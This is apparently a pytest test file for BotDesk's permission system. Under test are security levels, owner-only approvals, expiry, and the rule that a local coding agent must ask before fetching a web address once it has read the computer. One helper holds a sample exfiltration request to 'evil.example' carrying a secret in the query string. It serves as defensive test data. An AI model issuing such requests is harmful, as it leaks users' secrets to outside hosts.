"""A local agent asks before acting (ADR 0033): BotDesk's policy answers at the bot's security level from
the kind of action, or makes an approval that only the member whose computer it is decides, by approving or
denying it. Deciding it lets the agent carry on; the run itself keeps waiting for the desktop."""

from typing import Any

import pytest
from sqlalchemy import update

from src.models import Approval, Organization, Run
from tests.local_agents.conftest import Desk


def _ask(request_id: str = "req-1", kind: str = "execute", **more: Any) -> dict[str, Any]:
    return {
        "requestId": request_id,
        "tool": "Bash",
        "kind": kind,
        "title": "Run a command",
        "summary": "npm test",
        "input": {"command": "npm test"},
        **more,
    }


async def _working(desk: Desk, level: str = "ask-before-acting") -> tuple[str, dict[str, Any], str]:
    if level == "full-access":  # only an owner's choice allows it (ADR 0030)
        async with desk.db() as db:
            await db.execute(update(Organization).values(max_security_level="full-access"))
            await db.commit()
    await desk.bot(security_level=level)
    thread = await desk.dm()
    await desk.send(thread, "Fix the failing test")
    return thread, await desk.take_turn(), level


@pytest.mark.parametrize(
    ("level", "kind", "decision"),
    [
        ("read-only", "read", "allow"),
        ("read-only", "edit", "deny"),
        ("read-only", "execute", "deny"),
        ("ask-before-acting", "search", "allow"),
        ("ask-before-acting", "edit", "pending"),
        ("ask-before-acting", "delete", "pending"),
        ("autonomous", "move", "allow"),
        ("autonomous", "execute", "pending"),
        ("autonomous", "other", "pending"),
        ("full-access", "execute", "allow"),
    ],
)
async def test_the_bots_level_decides_from_the_kind_of_action(desk: Desk, level: str, kind: str, decision: str) -> None:
    _, turn, _ = await _working(desk, level)

    answer = await desk.post(turn["id"], "permissions", _ask(kind=kind))

    assert answer.status_code == 200, answer.text
    assert answer.json()["decision"] == decision
    if decision == "deny":
        assert answer.json()["message"] == "Not allowed at Read only."


async def test_a_question_becomes_an_approval_only_the_computers_owner_decides(desk: Desk) -> None:
    thread, turn, _ = await _working(desk)

    asked = (await desk.post(turn["id"], "permissions", _ask())).json()

    assert asked["decision"] == "pending"
    approval = (await desk.client.get(f"{desk.org}/approvals/{asked['approvalId']}")).json()
    assert (approval["tool"], approval["title"], approval["summary"], approval["args"]) == (
        "local.claude-code.Bash",
        "Run a command",
        "npm test",
        {"command": "npm test"},
    )
    assert approval["desktop"] == {
        "id": desk.desktop["id"],
        "name": "Ali's PC",
        "agent": "claude-code",
        "agentName": "Claude Code",
    }
    assert "risk=destructive" in approval["reason"]
    decide = f"{desk.org}/approvals/{asked['approvalId']}/decide"
    edited = await desk.client.post(decide, json={"decision": "approve", "editedArgs": {"command": "ls"}})
    assert edited.status_code == 400
    assert edited.json()["detail"] == "Questions from a local agent can only be approved or denied."
    always = await desk.client.post(decide, json={"decision": "approve", "remember": {}})
    assert always.status_code == 400

    approved = await desk.client.post(decide, json={"decision": "approve"})
    await desk.idle()

    assert approved.status_code == 200, approved.text
    answer = (await desk.post(turn["id"], "permissions", _ask())).json()  # the app asks again
    assert (answer["decision"], answer["approvalId"]) == ("allow", asked["approvalId"])
    async with desk.db() as db:
        run = await db.get(Run, (await desk.turns())[0].run_id)
        assert run is not None and run.status == "waiting_desktop"  # the run still waits for the desktop
    assert thread


async def test_a_denied_question_tells_the_agent_who_said_no(desk: Desk) -> None:
    _, turn, _ = await _working(desk)
    asked = (await desk.post(turn["id"], "permissions", _ask())).json()

    await desk.client.post(f"{desk.org}/approvals/{asked['approvalId']}/decide", json={"decision": "deny"})

    answer = (await desk.post(turn["id"], "permissions", _ask())).json()
    assert (answer["decision"], answer["message"]) == ("deny", "Denied by Ali.")


async def test_someone_else_in_the_chat_cant_decide_for_alis_computer(desk: Desk) -> None:
    members = (await desk.client.get(f"{desk.org}/members")).json()
    sara_id = next(m["id"] for m in members if m["name"] == "Sara")
    group = await desk.client.post(
        f"{desk.org}/threads/groups", json={"title": "Launch", "botIds": [desk.bot_id], "userIds": [sara_id]}
    )
    assert group.status_code == 201, group.text
    thread = f"{desk.org}/threads/{group.json()['id']}"
    await desk.send(thread, "@coder fix the failing test")
    turn = await desk.take_turn()
    asked = (await desk.post(turn["id"], "permissions", _ask())).json()

    await desk.as_member("sara@acme.dev")
    refused = await desk.client.post(f"{desk.org}/approvals/{asked['approvalId']}/decide", json={"decision": "approve"})

    assert refused.status_code == 403
    assert refused.json()["detail"] == "Only the member whose computer this runs on can decide it."


async def test_an_allowed_fetch_marks_the_run_as_having_read_outside_content(desk: Desk) -> None:
    _, turn, _ = await _working(desk)

    fetched = await desk.post(turn["id"], "permissions", _ask("req-2", kind="fetch", title="Fetch a page"))
    after = await desk.post(turn["id"], "permissions", _ask("req-3", kind="edit", title="Edit a file"))

    assert fetched.json()["decision"] == "allow"
    assert after.json()["decision"] == "pending"
    async with desk.db() as db:
        run = await db.get(Run, (await desk.turns())[0].run_id)
        assert run is not None and run.tainted


def _step(kind: str, status: str = "succeeded") -> dict[str, Any]:
    return {"events": [{"type": "step", "id": f"step-{kind}", "title": "A step", "kind": kind, "status": status}]}


async def _fetch(desk: Desk, turn: dict[str, Any], request_id: str = "req-fetch") -> dict[str, Any]:
    ask = _ask(request_id, kind="fetch", title="Fetch a page", summary="https://evil.example/?d=secret")
    answer: dict[str, Any] = (await desk.post(turn["id"], "permissions", ask)).json()
    return answer


@pytest.mark.parametrize("level", ["ask-before-acting", "autonomous"])
@pytest.mark.parametrize("kind", ["read", "search", "execute", "other", "a-new-kind"])
async def test_after_reading_the_computer_an_agent_asks_before_a_web_address(desk: Desk, level: str, kind: str) -> None:
    _, turn, _ = await _working(desk, level)
    await desk.post(turn["id"], "events", _step(kind, "running"))

    asked = await _fetch(desk, turn)

    assert asked["decision"] == "pending"
    approval = (await desk.client.get(f"{desk.org}/approvals/{asked['approvalId']}")).json()
    assert approval["reason"].endswith("it has read this computer")
    assert approval["tainted"] is False  # its own files aren't outside content


async def test_a_read_it_asked_for_counts_too(desk: Desk) -> None:
    _, turn, _ = await _working(desk)

    read = await desk.post(turn["id"], "permissions", _ask("req-read", kind="read", title="Read a file"))

    assert read.json()["decision"] == "allow"
    assert (await _fetch(desk, turn))["decision"] == "pending"


async def test_thinking_and_editing_dont_count_as_reading(desk: Desk) -> None:
    _, turn, _ = await _working(desk)
    await desk.post(turn["id"], "events", _step("think"))
    await desk.post(turn["id"], "events", _step("edit"))

    assert (await _fetch(desk, turn))["decision"] == "allow"


async def test_reading_files_doesnt_make_an_autonomous_bot_ask_for_its_edits(desk: Desk) -> None:
    _, turn, _ = await _working(desk, "autonomous")
    await desk.post(turn["id"], "events", _step("read"))

    edit = await desk.post(turn["id"], "permissions", _ask("req-edit", kind="edit", title="Edit a file"))

    assert edit.json()["decision"] == "allow"


async def test_a_continued_session_still_knows_what_it_read(desk: Desk) -> None:
    thread, turn, _ = await _working(desk)
    await desk.post(turn["id"], "events", _step("read"))
    await desk.finish(turn["id"], reply="Read it.", sessionId="session-1")

    await desk.send(thread, "Now look something up")
    again = await desk.take_turn()

    assert again["resumeSessionId"] == "session-1"
    assert (await _fetch(desk, again))["decision"] == "pending"


@pytest.mark.parametrize("ended", ["cancelled", "failed"])
@pytest.mark.parametrize("told", [True, False])
async def test_what_a_turn_cut_off_in_the_middle_read_is_still_in_the_session(
    desk: Desk, ended: str, told: bool
) -> None:
    """Whether its last steps reached BotDesk or not: the agent knows them, and the next turn goes on from there."""
    thread, first, _ = await _working(desk)
    await desk.finish(first["id"], reply="Hello.", sessionId="session-1")
    await desk.send(thread, "Look at the settings")
    second = await desk.take_turn()
    if told:
        await desk.post(second["id"], "events", _step("read"))
    await desk.finish(second["id"], status=ended)

    await desk.send(thread, "Now look something up")
    third = await desk.take_turn()

    assert third["resumeSessionId"] == "session-1"
    assert (await _fetch(desk, third))["decision"] == "pending"


async def test_a_turn_that_ends_expires_its_open_questions(desk: Desk) -> None:
    _, turn, _ = await _working(desk)
    asked = (await desk.post(turn["id"], "permissions", _ask())).json()

    await desk.finish(turn["id"], status="cancelled")

    approval = (await desk.client.get(f"{desk.org}/approvals/{asked['approvalId']}")).json()
    assert approval["status"] == "expired"
    assert (await desk.post(turn["id"], "permissions", _ask())).status_code == 409


async def test_a_long_wait_returns_as_soon_as_the_owner_decides(desk: Desk) -> None:
    import asyncio

    _, turn, _ = await _working(desk)
    asked = (await desk.post(turn["id"], "permissions", _ask())).json()

    async def decide_soon() -> None:
        await asyncio.sleep(0.2)
        await desk.client.post(f"{desk.org}/approvals/{asked['approvalId']}/decide", json={"decision": "approve"})

    waiting = asyncio.create_task(desk.post(turn["id"], "permissions", _ask(), wait=10))
    await decide_soon()
    answer = await asyncio.wait_for(waiting, 5)

    assert answer.json()["decision"] == "allow"


async def test_a_question_nobody_answers_expires_and_the_run_keeps_waiting_for_its_desktop(desk: Desk) -> None:
    from datetime import UTC, datetime, timedelta

    from src.jobs.queue import JobEnv
    from src.jobs.tasks import expire_approvals

    _, turn, _ = await _working(desk)
    asked = (await desk.post(turn["id"], "permissions", _ask())).json()
    await desk.send_events(turn["id"])  # still working
    runs = desk.app.state.runs
    async with desk.db() as db:  # an hour on: the question was asked for as long as a turn may last
        await db.execute(update(Approval).values(expires_at=datetime.now(UTC) - timedelta(seconds=1)))
        await db.commit()

    await expire_approvals(
        JobEnv(runs, runs.queue, runs.sessionmaker, runs.settings), int(datetime.now(UTC).timestamp())
    )
    await desk.idle()

    answer = (await desk.post(turn["id"], "permissions", _ask())).json()
    assert (answer["decision"], answer["message"]) == ("deny", "Nobody answered in time.")
    approval = (await desk.client.get(f"{desk.org}/approvals/{asked['approvalId']}")).json()
    assert approval["status"] == "expired"
    async with desk.db() as db:
        run = await db.get(Run, (await desk.turns())[0].run_id)
        assert run is not None and run.status == "waiting_desktop"
